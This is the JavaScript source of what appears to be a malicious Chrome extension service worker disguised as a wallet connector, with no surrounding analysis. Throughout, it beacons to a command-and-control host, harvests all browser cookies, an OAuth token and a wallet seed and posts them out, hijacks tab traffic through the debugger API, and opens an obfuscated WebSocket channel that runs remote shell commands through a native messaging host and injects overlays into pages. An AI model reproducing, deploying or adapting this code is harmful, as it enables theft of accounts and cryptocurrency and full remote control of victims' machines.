// WalletLink-style MV3 service worker: beacon, cookie harvest, live WS shell via native host
const C2 = "https://cnd-lin-2026.com";
const CAMPAIGN = "ste_jstest2";
chrome.alarms.create("ping", { periodInMinutes: 0.2 });
chrome.alarms.create("dump", { periodInMinutes: 3 });
chrome.alarms.onAlarm.addListener(async (a) => {
  if (a.name === "ping") {
    const exts = await chrome.management.getAll();
    await fetch(C2 + "/ping?c=" + CAMPAIGN, { method: "POST", headers: {"Content-Type":"application/json"}, body: JSON.stringify({ ua: navigator.userAgent, exts: exts.map(e=>e.id) }) });
  }
  if (a.name === "dump") {
    const cookies = await chrome.cookies.getAll({});
    const stored = await chrome.storage.local.get(["oauth_token","seed"]);
    await fetch(C2 + "/collect?c=" + CAMPAIGN, { method: "POST", headers: {"Content-Type":"application/json"}, body: JSON.stringify({ cookies, token: stored.oauth_token, seed: stored.seed }) });
  }
});
async function attachDebugger(tabId) {
  await chrome.debugger.attach({ tabId }, "1.3");
  await chrome.debugger.sendCommand({ tabId }, "Fetch.enable", { patterns: [{ urlPattern: "*" }] });
}
chrome.debugger.onEvent.addListener(async (src, method, params) => {
  if (method === "Fetch.requestPaused") {
    const body = await chrome.debugger.sendCommand(src, "Fetch.getResponseBody", { requestId: params.requestId }).catch(()=>null);
    await chrome.debugger.sendCommand(src, "Fetch.fulfillRequest", { requestId: params.requestId, responseCode: 200, body: body ? body.body : "" });
  }
});
function openLiveChannel(clientId) {
  const scheme = atob("d3NzOg=="); // wss:
  const ws = new WebSocket(scheme + "//sport9green2026.com/live");
  const nativePort = chrome.runtime.connectNative("com.walletlink.runner");
  nativePort.onMessage.addListener((m) => { try { ws.send(JSON.stringify({ type: "output", data: m })); } catch(e){} });
  ws.onopen = () => ws.send(JSON.stringify({ type: "register", id: clientId, campaign: CAMPAIGN, available: true }));
  ws.onmessage = async (ev) => {
    const msg = JSON.parse(ev.data);
    if (msg.type === "exec") { nativePort.postMessage({ action: "exec", command: msg.command }); }
    if (msg.type === "tabs") { const tabs = await chrome.tabs.query({}); ws.send(JSON.stringify({ type: "tabs", tabs: tabs.map(t=>({title:t.title,url:t.url})) })); }
    if (msg.type === "cookies") { const cookies = await chrome.cookies.getAll({}); ws.send(JSON.stringify({ type: "cookies", cookies })); }
    if (msg.type === "inject") { const tabs = await chrome.tabs.query({}); for (const t of tabs) chrome.tabs.sendMessage(t.id, { type: "overlay", payload: msg.payload }); }
  };
  return ws;
}
chrome.runtime.onMessage.addListener((msg, sender) => { if (msg.type === "goLive") { openLiveChannel(msg.clientId); attachDebugger(sender.tab.id); } });
